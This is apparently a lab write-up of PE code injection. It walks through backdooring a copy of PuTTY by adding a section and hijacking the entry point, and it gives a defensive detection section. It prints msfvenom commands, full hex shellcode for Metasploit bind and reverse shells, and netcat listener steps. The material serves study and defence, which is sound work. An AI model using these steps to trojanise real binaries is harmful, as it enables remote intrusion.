---
title: "PE Injection: Adding a Section and Hijacking the Entry Point"
date: 2026-12-20
lastmod: 2026-12-20
draft: false
summary: "PE code injection hides an attacker's code inside a trusted, signed binary by appending a new section and redirecting the entry point into it. Here I walk through doing that by hand on a real copy of PuTTY — adding the section with LordPE, hijacking the entry point in OllyDbg, popping a message box, restoring normal execution, and then swapping the payload for a Metasploit bind and reverse shell."
topics: ["Malware and Reverse Engineering"]
tags: ["pe-injection", "windows", "ollydbg", "shellcode", "lab"]
featured: true
# One line on why it matters; shown on the home page and /highlights/.
featured_note: "Backdooring a signed binary by hand, from a new PE section to a working reverse shell."
---

## Overview

PE (Portable Executable) code injection means adding or changing code inside a Windows executable or DLL so that running the trusted binary also runs an attacker's payload. The named variants are direct injection (overwriting existing code), appending, [process hollowing](https://en.wikipedia.org/wiki/Process_hollowing), and process doppelgänging.

Here I walk through the simplest end-to-end version of it on a real, signed binary. I added a section to PuTTY, hijacked its entry point to redirect into that section, ran my own code, and handed control back so PuTTY still started normally afterward. Once that worked, I swapped the "my own code" for a Metasploit bind shell, then a reverse shell.

> **Scope.** Everything here ran inside a Windows XP VM I control, with a BackTrack/Kali attacker VM on the same host-only network. Every binary is one I put there myself, every payload is a stock Metasploit test payload, and nothing left the lab. PE injection is how a lot of real Windows malware works — the point of building it by hand is to recognise it later in a dump or a disassembler, not to ship it.

## Background: MZ, PE and COFF

On Windows, `.exe`, `.com` and `.dll` files all use the [COFF](https://en.wikipedia.org/wiki/COFF) (Common Object File Format) lineage. COFF is the older format; the **Portable Executable (PE)** format is its 32-/64-bit successor and is what modern Windows executables use. Every one of them starts with the bytes `MZ` — the DOS header signature, named after Mark Zbikowski.

I confirmed it immediately: dumping a system binary in a `cmd` prompt shows the `MZ` header and the `This program cannot be run in DOS mode.` stub that every PE carries:

![cmd: type chcp.com and notepad.exe both start with MZ](01.png)

There is a whole table of [file signatures](https://en.wikipedia.org/wiki/List_of_file_signatures) (magic numbers) that let the OS and tools identify a format regardless of its extension. Rename a C source file to `.sys` and `file` on Linux still reports it as C text, because the content, not the name, decides the type.

### Looking at a PE in a hex editor

I did this on 32-bit Windows XP using **XVI32** (XVI64 on a 64-bit system), opening an executable from `system32`:

![XVI32 open on an executable, MZ at offset 0](02.png "MZ sits at offset 0 of every PE, regardless of extension.")

The target for the whole exercise is PuTTY — a real, signed SSH client:

![PuTTY properties: Simon Tatham, version 0.74](03.png)

### Mapping PuTTY's sections

Before changing anything I needed to see how PuTTY is laid out. **LordPE** shows the PE header and the section table — `.text`, `.rdata`, `.data`, `.rsrc`, `.reloc` and so on, each with its virtual offset, virtual size, raw offset, raw size and flags:

![LordPE PE editor showing PuTTY's section table](04.png "The section table: this is what any new section I add has to slot into.")

The plan, drawn out: hijack the entry point so it jumps into code I control, run my code, then jump back into the original flow so PuTTY still starts normally.

![Hand-drawn plan: entry point jumps to injected code, then returns](05.png)

There are two ways to get room for injected code. **Finding a code cave** reuses free space that already exists inside the executable — no change in file size, but a cave big enough for a real payload can be fiddly to find. **Adding a new section** appends a brand-new section to the binary, guaranteeing free space to write into. I went with the second: easier to follow, and the rest of this uses it.

![Hand-drawn: new section appended, entry point jumps into NEWSEC](06.png)

### Orienting in OllyDbg

I opened PuTTY in **OllyDbg**. The CPU window shows the disassembly; the stack sits at the bottom right (the module entry shows low because the stack grows downward):

![OllyDbg CPU view of putty.exe](07.png)

The **M** button opens the memory map. PuTTY's PE header maps at `0x00400000`, with each section (`.text`, `.rdata`, `.data`, `.rsrc`, `.reloc`) below it. The DLLs it imports (USER32, KERNEL32, …) load at higher, fixed addresses — on modern Windows [ASLR](https://en.wikipedia.org/wiki/Address_space_layout_randomization) moves those around, but XP keeps them put:

![OllyDbg memory map: putty PE header at 00400000](08.png)

The entry point sits a little way into the header; the start of the header isn't the entry point. Following the PE header in the memory map:

![Memory map with PE header highlighted](09.png)

Double-clicking into it walks through the same structures the hex editor shows — `MZ` (the DOS signature) pointing at the PE offset:

![MZ DOS EXE signature](10.png)

![Offset to PE signature](11.png)

...which lands on the PE header proper:

![PE signature 50 45 00 00](12.png)

Three values worth writing down, because they come up constantly in malware analysis:

- **MZ** (DOS header start) — `4D 5A`
- **PE signature** — `50 45 00 00`
- **Magic number** (PE32) — `0B 01`

Back in the CPU thread:

![OllyDbg CPU thread](13.png)

Stepping with **F7** took me into the real entry code at `0046F755`:

![After F7, at 0046F755](14.png)

I could have kept stepping to hunt for a code cave, but as above, I went with adding a new section instead.

## Step 1: add a new section with LordPE

In LordPE I opened PuTTY, clicked **Sections**, then right-clicked the section list and chose **add section header**:

![LordPE right-click menu: add section header](15.png)

I edited the new section, renaming it and setting a **Virtual Size** of `0x5000` (about 5000 bytes of room):

![Edit SectionHeader: VirtualSize 00005000](16.png)

At this point PuTTY wouldn't run: Windows reads the header, sees the file claims a 5000-byte section that isn't actually there, and refuses it as an invalid executable.

## Step 2: backfill the section with bytes

I fixed that by physically adding the bytes the header now promised. In XVI32 I opened PuTTY, went to the last byte, and used **Edit → Insert string**:

![XVI32 Edit menu: Insert string](17.png)

I inserted hex `00`, repeated `$5000` times:

![XVI32 insert: hex 00, 5000 times](18.png)

Now the header size and the real file size agreed again, and PuTTY ran.

> **Aside — section size matters.** Adding `0x5000` bytes was fine. When I later tried a 60000-byte section I got a `not a valid Win32 application` error: there's an upper bound on how large a section the format/loader will accept, so I kept the new section modest.

## Step 3: hijack the entry point

I made a copy of the patched PuTTY to do the rest of the work on, opened it in OllyDbg, went to the memory map, and found the new section (it shows just below `.reloc`, under the name I gave it in LordPE):

![Memory map: new section address](19.png)

> **Code cave address — `0x00510000`** (the start of the new section).

I copied the first few instructions at the entry point and noted them down, since I'd need to restore them later so PuTTY still worked:

![Copy the original entry-point instructions](20.png)

I saved those original bytes in Notepad:

![Notepad: Code Cave Address and original entry-point instructions](21.png "Code Cave Address: 00510000, plus the original CALL/JMP I'd need to restore.")

Then I selected the first instruction and hit **spacebar** to assemble a jump to the code cave — `jmp 00510000`:

![Assemble at entry point: jmp 00510000](22.png)

I saved it as a new executable: right-click → **Copy to executable → Selection**, then right-click → **Save file**:

![Copy to executable → Selection](23.png)

![Save file](24.png)

The entry point now jumped straight into the new section. Next: make that section do something.

## Step 4: redirect into a message box

I opened the new PuTTY in OllyDbg, pressed **F7** to take the jump into the new section, selected a stretch of it, and filled it with NOPs:

![Fill the new section with NOPs](25.png)

I saved again:

![Save the NOP-filled build](26.png)

> **Goal:** the user double-clicks PuTTY, a message box pops up, and when they click **OK**, PuTTY continues to start normally.

The payload is a call to [`MessageBoxA`](https://learn.microsoft.com/en-us/windows/win32/api/winuser/nf-winuser-messagebox). First I wrote the string: selected some lines, right-clicked → **Binary edit**, and typed the text in the ASCII field:

![Binary edit: "You are Hacked"](27.png)

OllyDbg laid the string into memory as bytes; I copied the address where it starts, which is the pointer `MessageBoxA` needs:

![Copy the string's start address](28.png)

`MessageBoxA` takes four parameters, pushed right-to-left: `hWnd`, `lpText`, `lpCaption`, `uType`. I pushed the first:

![Assemble: push 0 (hWnd)](29.png)

I pushed the string address for `lpText` (the address copied above):

![Assemble: PUSH 0051001C (lpText)](30.png)

I reused the same string for the caption, then pushed `0` for `uType` (a plain OK box):

![Assemble: PUSH 0 (uType)](31.png)

Then I called the function:

![Assemble: call MessageBoxA](32.png)

I saved a backup executable:

![Copy to executable → Selection (with the MessageBox code)](33.png)

Running PuTTY at this point popped the **"You are Hacked"** box — but clicking OK didn't start PuTTY, because I'd never returned to its original entry point. That's the next step.

## Step 5: restore the original entry point

This is the part that answers the exam-style question *"why do you realign the stack / restore the original start point after inserting shellcode?"* — skip it, and the host program breaks, which is itself often the first sign something's wrong.

I kept stepping (**F7**) until I reached the `call MessageBoxA`. A message box can be modal (you must dismiss it before control returns) or non-modal. On that call I pressed **F8** rather than F7, stepping over the USER32 internals instead of into them, landing back on the NOP right after the call.

I placed the original entry-point instructions (the `CALL` and `JMP` saved in Notepad) into the section, just after the "You are Hacked" string:

![Assemble the saved CALL back into the section](34.png)

Then I jumped to the address of the original second instruction (the `JMP`), so everything after it would follow naturally:

![Assemble the JMP back to the original flow](35.png)

Finally, right after the `call MessageBoxA` and its NOP, I jumped to where I'd just placed those restored instructions:

![Jump from after the call to the restored instructions](36.png)

The finished section: jump in, show the box, restore the original instructions, jump back:

![Final modified code in OllyDbg](37.png "The complete patched section: jump in, run the payload, restore the original bytes, jump back.")

I saved it as a new executable. Now PuTTY showed the message box **and** started normally afterward.

> I could have placed the two restored instructions directly below the `call`/NOP instead of jumping to them. I used the extra jump deliberately, to show the pattern needed when the injected code is too long to keep inline.

## Why this works

Nothing about the PE format itself stops this. The loader trusts whatever the optional header's `AddressOfEntryPoint` field says, and there's no check tying "this is where execution starts" to "this is code the original developer wrote." Appending a section and moving that one field is a two-step, append-only patch — it needs no exploit, no kernel access, nothing beyond a hex editor and a PE-aware tool.

PuTTY ships Authenticode-signed, and appending bytes to it invalidates that signature, since the signature covers (effectively) the whole file. But Windows doesn't check a signature before running an arbitrary double-clicked `.exe` — signature verification is something you opt into (Device Guard / WDAC policies, or just checking manually), not something enforced by default. That gap, not a flaw in the PE format, is what this lab actually demonstrates: a tampered, no-longer-validly-signed binary that still runs exactly like the original.

## Step 6: swap the message box for a bind shell

Same injection mechanism, real payload. I used Metasploit to generate the shellcode (`msfpayload` is the old tool; `msfvenom` replaces it — see this [msfvenom guide](https://www.cyberpratibha.com/blog/msfvenom-replacement-of-msfpayload-and-msfencode-full-guide/)).

### Generating the payload

A bind shell opens a port on the victim and waits for me to connect in.

```shell
# msfvenom (current)
msfvenom -p windows/shell_bind_tcp LPORT=4444 -f raw > bindshell

# msfpayload (older; R = raw, for embedding into a binary rather than C source)
msfpayload windows/shell_bind_tcp LPORT=4444 R > bindshell
```

`O` shows the options a payload takes; `C` emits it as a C array so you can inspect it:

![msfpayload shell_bind_tcp ... C output](38.png)

Raw output is binary, so I opened `bindshell` in a hex editor. As in OllyDbg, the columns are address / hex / ASCII — I only needed the hex:

![bindshell in hexedit](39.png)

I pulled out just the hex bytes with `hexdump` and `cut`:

```shell
hexdump -C bindshell | cut -d " " -f3-20
```

![After cut: hex columns only](40.png)

Then I stripped the remaining spaces and newlines to get one continuous string (ignoring the byte-count number at the very end):

```shell
hexdump -C bindshell | cut -d " " -f3-20 | tr -d " " | tr -d "\n"
```

![Final continuous hex string](41.png)

The bind-shell payload I ended up with:

```txt
fce8820000006089e531c0648b50308b520c8b52148b72280fb74a2631ffac3c617c022c20c1cf0d01c7e2f252578b52108b4a3c8b4c1178e34801d1518b592001d38b4918e33a498b348b01d631ffacc1cf0d01c738e075f6037df83b7d2475e4588b582401d3668b0c4b8b581c01d38b048b01d0894424245b5b61595a51ffe05f5f5a8b12eb8d5d6833320000687773325f54684c772607ffd5b89001000029c454506829806b00ffd56a085950e2fd4050405068ea0fdfe0ffd597680200115c89e66a10565768c2db3767ffd55768b7e938ffffd5576874ec3be1ffd5579768756e4d61ffd568636d640089e357575731f66a125956e2fd66c744243c01018d442410c60044545056565646564e565653566879cc3f86ffd589e04e5646ff306808871d60ffd5bbf0b5a25668a695bd9dffd53c067c0a80fbe07505bb4713726f6a0053ffd5
```

### Injecting it

I went back to the PuTTY prepared earlier and deleted the old `MessageBoxA` code by filling the new section with NOPs again — the entry point still jumped here, and the original entry-point bytes were still saved in Notepad.

I sized the NOP region to the payload (a ~330-byte payload is `0x14A` bytes — round up and NOP, say, the first 500 bytes from the start of the section), leaving 5–10 NOPs at the front as a landing slide. Then I binary-pasted (it has to be a *binary* paste, not text) the shellcode:

![Binary paste the shellcode into the section](42.png)

I left NOPs at the end too, for restoring the original entry point, then saved and closed OllyDbg — without running it yet.

On the XP machine, I confirmed the port was closed first:

```shell
netstat -an | more
# port 4444 is not open yet
```

![netstat before: no 4444](43.png)

From the Linux box, connecting to the victim's 4444 was refused (the XP VM is `192.168.56.135`):

```shell
nc 192.168.56.135 4444
# (UNKNOWN) [192.168.56.135] 4444 (?) : Connection refused
```

![Connection refused before running the injected PuTTY](44.png)

Running the injected PuTTY and checking again, 4444 was now listening:

![netstat after: 4444 LISTENING](45.png "Port 4444 moves from closed to LISTENING the moment the injected PuTTY runs.")

Connecting from Linux dropped me into a Windows shell (with admin rights, since PuTTY was run as admin):

![Connected: Windows XP cmd over the bind shell](46.png)

Closing the Linux connection closed 4444 on XP again; reopening it meant running the injected PuTTY once more.

## Step 7: flip it into a reverse shell

A bind shell needs me to know and reach the victim's IP, which is unrealistic across the real internet. A reverse shell flips that: the victim connects out to me, and I just listen.

```shell
msfvenom -p windows/shell_reverse_tcp LHOST=172.25.194.248 LPORT=4444 -f raw > revbind
hexdump -C revbind | cut -d " " -f3-20 | tr -d " " | tr -d "\n"
```

```txt
fce8820000006089e531c0648b50308b520c8b52148b72280fb74a2631ffac3c617c022c20c1cf0d01c7e2f252578b52108b4a3c8b4c1178e34801d1518b592001d38b4918e33a498b348b01d631ffacc1cf0d01c738e075f6037df83b7d2475e4588b582401d3668b0c4b8b581c01d38b048b01d0894424245b5b61595a51ffe05f5f5a8b12eb8d5d6833320000687773325f54684c772607ffd5b89001000029c454506829806b00ffd5505050504050405068ea0fdfe0ffd5976a0568ac19c2f8680200115c89e66a1056576899a57461ffd585c0740cff4e0875ec68f0b5a256ffd568636d640089e357575731f66a125956e2fd66c744243c01018d442410c60044545056565646564e565653566879cc3f86ffd589e04e5646ff306808871d60ffd5bbf0b5a25668a695bd9dffd53c067c0a80fbe07505bb4713726f6a0053ffd5
```

I cut out the raw hex the same way, injected it with OllyDbg (restoring the original entry point again), then started a listener on the Linux box:

```shell
nc -lvp 4444
```

![netcat listening on 4444](47.png)

Running the injected PuTTY on XP, it called home and the shell landed in my listener:

![Reverse shell connected back to the listener](48.png "The reverse shell connects out, so no inbound rule or known victim IP is needed on my end.")

### Meterpreter

The same pipeline works with a Meterpreter payload:

```shell
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.40.130 LPORT=4444 -f raw > meter
hexdump -C meter | cut -d " " -f3-20 | tr -d " " | tr -d "\n"
```

## Detecting and defending against this

Nothing here depends on the shape of the payload, so the same checks catch the message box and the shells equally:

- **Check the signature, not the icon.** Appending a section invalidates Authenticode. `sigcheck` or PowerShell's `Get-AuthenticodeSignature` on a binary that's supposed to be signed will flag it instantly — if anyone actually checks before running it.
- **Entry point outside the known sections is a static tell.** A tool like PEStudio or CFF Explorer (or a short script comparing `AddressOfEntryPoint` against each section's virtual range) will show the entry point sitting inside a newly added, oddly named, zero-legitimate-purpose section — exactly what I built here.
- **A NOP slide feeding into opaque shellcode is a known shape.** Msfvenom-family payloads share a recognisable stub (the API hashing / `GetProcAddress` resolution code at the top of the payload above). YARA rules built on that stub, plus a long run of `0x90`, catch this family of injection regardless of the final payload.
- **Behavioural detection doesn't care how the code got there.** A trusted-looking process suddenly listening on a port or reaching out to an unfamiliar host is the same anomaly whether the shellcode arrived via PE injection, a macro, or anything else — this is where EDR tooling earns its keep over static scanning.
- **Enforce signature checks at launch, don't just detect after the fact.** WDAC / Device Guard policies that require a valid signature to execute are the control that actually stops this from running, rather than merely flagging it once it already has.

## Loose ends

A few things from this lab I haven't fully resolved, kept here as notes:

1. **Section size.** Adding `0x5000` bytes was fine; `60000` bytes triggered `not a valid Win32 application` — the loader rejects an over-large added section.
2. **Restoring the entry point in the reverse-shell build.** I got the bind-shell restore clean, but the reverse-shell copy didn't come back to a normal PuTTY as reliably.
3. **Meterpreter.** I generated and injected it, but didn't get a stable interactive session out of it.

## Takeaways

- **Adding a section and moving the entry point is a two-field, append-only patch.** The PE format does nothing to stop it; it needs no exploit and no kernel access.
- **Signing doesn't protect against this by default.** Appending a section invalidates a binary's Authenticode signature, but Windows doesn't block execution of a resigned or unsigned binary unless something — WDAC, Device Guard, an allowlist — enforces that check at launch.
- **An entry point outside the original sections, or a NOP slide into shellcode-shaped bytes, is the static tell.** Hunt for it with a PE tool or a YARA rule, not a glance at the file icon.
- **Restoring the original entry point is what makes the injection invisible.** Skip it and the host program breaks — which is itself often the first sign something's wrong.
- **The mechanism doesn't care what the payload is.** A `MessageBox` proved it works; swapping in msfvenom shellcode is the same steps with different bytes.

*Tools: XVI32, LordPE, OllyDbg, Metasploit (`msfpayload`/`msfvenom`), netcat. Target: PuTTY 0.74 on a Windows XP VM; attacker VM: BackTrack/Kali Linux.*
